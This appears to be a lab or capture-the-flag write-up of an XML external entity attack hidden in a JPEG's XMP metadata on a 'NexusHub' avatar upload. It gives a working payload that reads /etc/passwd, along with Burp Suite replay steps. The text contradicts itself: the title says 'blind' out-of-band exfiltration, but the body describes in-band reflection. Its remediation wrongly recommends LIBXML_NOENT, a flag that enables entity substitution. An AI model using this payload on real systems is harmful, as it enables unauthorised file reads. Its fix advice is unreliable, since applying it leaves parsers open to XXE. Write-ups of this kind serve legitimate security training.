---
title: "Blind XXE via JPEG XMP Metadata Injection (Informatica OOB Exfiltration)"
date: 2026-11-15
slug: "images"
categories: ["XML External Entity"]
author: "Bhagirath Saxena"
cover:
  image: "cover.png"
  relative: true
description: "Blind XXE via JPEG XMP Metadata Injection (Informatica OOB Exfiltration) Description Affected URL: https://images.pwnedbox.site/index.php The NexusHub application allows users to upload a profile..."
summary: "Blind XXE via JPEG XMP Metadata Injection (Informatica OOB Exfiltration) Description Affected URL: https://images.pwnedbox.site/index.php The NexusHub application allows users to upload a profile..."
ShowToc: true
TocOpen: false
---
Blind XXE via JPEG XMP Metadata Injection (Informatica OOB Exfiltration)

## Description
**Affected URL:** https://images.pwnedbox.site/index.php

The NexusHub application allows users to upload a profile avatar image
(JPEG/PNG) through the Account Settings page. The server parses XMP
metadata embedded in the uploaded image. XMP is an XML-based metadata
format, and the server's XML parser processes external entity
declarations without restriction.

By embedding a malicious DOCTYPE with a file:// external entity inside
the XMP metadata block of an uploaded file, an attacker can read
arbitrary local files from the server. The expanded entity value is
reflected back in the JSON response under the "metadata" field, making
this a Classic (in-band) XXE triggered through image metadata parsing.

## Steps to Reproduce
1. Log in to NexusHub at https://images.pwnedbox.site/ and navigate
   to Settings → Profile.
2. Upload any JPEG image as an avatar and intercept the POST request
   to /index.php in Burp Suite.
   Normal request:
   - Content-Type: application/xml (XMP metadata block sent directly)
   - Body: standard XMP/RDF block with &lt;?xpacket ...?&gt; wrapper,
     &lt;x:xmpmeta&gt;, &lt;rdf:RDF&gt;, &lt;rdf:Description&gt; structure
3. Send the intercepted request to Repeater.
4. Replace the XMP body with the following XXE payload injected into
   the XMP metadata block:
   &lt;?xpacket begin="" id="W5M0MpCehiHzreSzNTczkc9d"?&gt;
   &lt;!DOCTYPE foo [ &lt;!ENTITY payload SYSTEM "file:///etc/passwd"&gt; ]&gt;
   &lt;x:xmpmeta xmlns:x="adobe:ns:meta/"&gt;
     &lt;rdf:RDF xmlns:rdf="http://www.w3.org/1999/02/22-rdf-syntax-ns#"&gt;
       &lt;rdf:Description rdf:about=""
         xmlns:dc="http://purl.org/dc/elements/1.1/"&gt;
         &lt;dc:creator&gt;&payload;&lt;/dc:creator&gt;
         &lt;dc:description&gt;Profile avatar&lt;/dc:description&gt;
       &lt;/rdf:Description&gt;
     &lt;/rdf:RDF&gt;
   &lt;/x:xmpmeta&gt;
   &lt;?xpacket end="w"?&gt;
5. Send the request. The full contents of /etc/passwd are returned
   in the "metadata" field of the JSON response.

## POC (Proof of Concept)
![](poc1.png)
![](poc2.png)

## Impact
An attacker can read arbitrary local files from the server by embedding
external entity references inside the XMP metadata block of an uploaded
image. The full /etc/passwd was retrieved via the metadata field in the
response. This vector is non-obvious as the injection point is image
metadata rather than a form field or API parameter.

## Remediation
1. Disable external entity processing when parsing XMP/XML metadata —
   use LIBXML_NOENT | LIBXML_NONET flags and disable DOCTYPE loading.
2. Use a dedicated image metadata library that sanitizes XMP content
   before parsing (e.g. strip DOCTYPE declarations at the raw string
   level before passing to the XML parser).
3. Do not reflect raw parsed metadata values in API responses.
